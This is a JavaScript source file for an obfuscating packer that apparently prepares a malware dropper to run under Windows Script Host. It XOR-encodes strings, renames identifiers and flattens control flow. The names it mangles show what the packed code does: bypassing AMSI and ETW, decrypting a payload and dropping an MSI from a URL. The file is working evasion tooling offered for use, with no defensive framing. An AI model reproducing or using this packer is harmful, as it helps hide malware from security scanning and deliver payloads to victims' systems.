// packer.js — ES5 emitter packer for the generated dropper, Node 18+
// Layers: string array + XOR stream decode, identifier mangling, switch-state CFF
// Output runs in JScript 5.8 (cscript/wscript). No let/const/arrow in emitted code.

const crypto = require("crypto");

// --- Build a JScript-safe string array decoder stub ---
// Strings are stored as UTF-16 code unit arrays, XOR'd with a rolling key.
function encodeStrings(strings, salt) {
    const key = crypto.createHash("sha256").update(salt).digest();
    const encoded = strings.map((s, idx) => {
        const units = [];
        for (let i = 0; i < s.length; i++) {
            const c = s.charCodeAt(i);
            const k = key[(idx + i) % key.length];
            units.push(c ^ k);
        }
        return units;
    });
    return { encoded, key: Array.from(key) };
}

function emitStringDecoder(encoded, key) {
    return `
var _K=[${key.join(",")}];
var _S=[${encoded.map(u => "[" + u.join(",") + "]").join(",")}];
function _D(i){
  var a=_S[i],r="",k=_K;
  for(var j=0;j<a.length;j++){r+=String.fromCharCode(a[j]^k[(i+j)%k.length]);}
  return r;
}`.trim();
}

// --- Random short identifier (ES5 safe: starts with letter or _) ---
function randIdent(existing) {
    const chars = "abcdefghijklmnopqrstuvwxyz";
    let id;
    do {
        id = "_" + Array.from(crypto.randomBytes(4)).map(b => chars[b % 26]).join("");
    } while (existing.has(id));
    existing.add(id);
    return id;
}

// --- Rename a set of known identifiers in a code string ---
function mangle(code, idents, existing) {
    const map = new Map();
    for (const name of idents) map.set(name, randIdent(existing));
    // Replace longest first to avoid partial collisions (e.g. "args" vs "a")
    const sorted = [...map.keys()].sort((a, b) => b.length - a.length);
    let out = code;
    for (const name of sorted) {
        const re = new RegExp("\\b" + name.replace(/[.*+?^${}()|[\]\\]/g, "\\$&") + "\\b", "g");
        out = out.replace(re, map.get(name));
    }
    return out;
}

// --- Wrap the entry body in a shuffled switch-state machine ---
function controlFlowWrap(body, statements, salt) {
    // statements: array of complete ES5 statements that can run in any order given state var
    // We shuffle the case labels but keep execution order via explicit state transitions.
    const order = statements.map((_, i) => i);
    const rng = crypto.createHash("sha256").update(salt + ":cff").digest();
    for (let i = order.length - 1; i > 0; i--) {
        const j = rng[i % rng.length] % (i + 1);
        [order[i], order[j]] = [order[j], order[i]];
    }
    const stateMap = new Map();
    order.forEach((origIdx, newPos) => stateMap.set(origIdx, newPos));
    const cases = order.map((origIdx, pos) => {
        const next = origIdx + 1;
        const nextPos = stateMap.has(next) ? stateMap.get(next) : 999;
        const stmt = statements[origIdx].replace(/__NEXT__/g, nextPos);
        return `case ${pos}:${stmt}break;`;
    }).join("");
    return `var _st=0,_max=60;while(_st!==999&&_max-->0){switch(_st){${cases}default:_st=999;break;}}`;
}

// --- Pack a plain ES5 dropper source into an obfuscated ES5 file ---
function packDropper(source, salt) {
    // 1. Pull out string literals into the encoded array
    const stringRe = /"((?:[^"\\]|\\.)*)"/g;
    const strings = [];
    const indexed = source.replace(stringRe, (_, raw) => {
        // Unescape common sequences so the char-code round-trip is exact
        const unescaped = raw
            .replace(/\\n/g, "\n").replace(/\\r/g, "\r").replace(/\\t/g, "\t")
            .replace(/\\"/g, '"').replace(/\\\\/g, "\\");
        strings.push(unescaped);
        return `_D(${strings.length - 1})`;
    });

    // 2. Mangle known identifiers
    const existing = new Set();
    const idents = [
        "PAYLOAD_B64", "KEY_B64", "IV_B64", "bypassAMSI", "bypassETW",
        "b64decode", "b64ToUtf8", "decryptPayload", "dropMSI",
        "payloadB64", "payloadJson", "cfg", "msiUrl", "args",
        "tmpDir", "msiName", "msiPath", "http", "stream", "shell",
        "k32", "amsi", "addr", "patch", "oldProt", "procs", "chars",
        "out", "bytes", "cipher", "key", "iv", "fso", "tmp", "fr",
        "outB64", "cmd", "msi_url", "msi_url", "i", "j", "p", "s"
    ];
    let body = mangle(indexed, idents, existing);

    // 3. Split top-level execution into CFF statements
    const lines = body.split("\n").map(l => l.trim()).filter(Boolean);
    const statements = [];
    let i = 0;
    while (i < lines.length) {
        const line = lines[i];
        if (line.startsWith("function ") || line.startsWith("var _K") || line.startsWith("var _S")) {
            statements.push(line); i++; continue;
        }
        // Group contiguous setup lines
        statements.push(line);
        i++;
    }
    // Inject explicit state transition at end of each case except last
    const hooked = statements.map((s, idx) => {
        if (idx === statements.length - 1) return s;
        return s + " __NEXT__;";
    });

    const decoder = emitStringDecoder(...(() => {
        const { encoded, key } = encodeStrings(strings, salt);
        return [encoded, key];
    })());
    const cff = controlFlowWrap(body, hooked, salt);

    // 4. Wrap everything in a self-invoking IIFE with a junk comment header
    const header = `/* ${crypto.createHash("sha256").update(salt).digest("hex").slice(0, 12)} */\n`;
    return header + `(function(){${decoder}\n${cff}})();`;
}

module.exports = { packDropper };
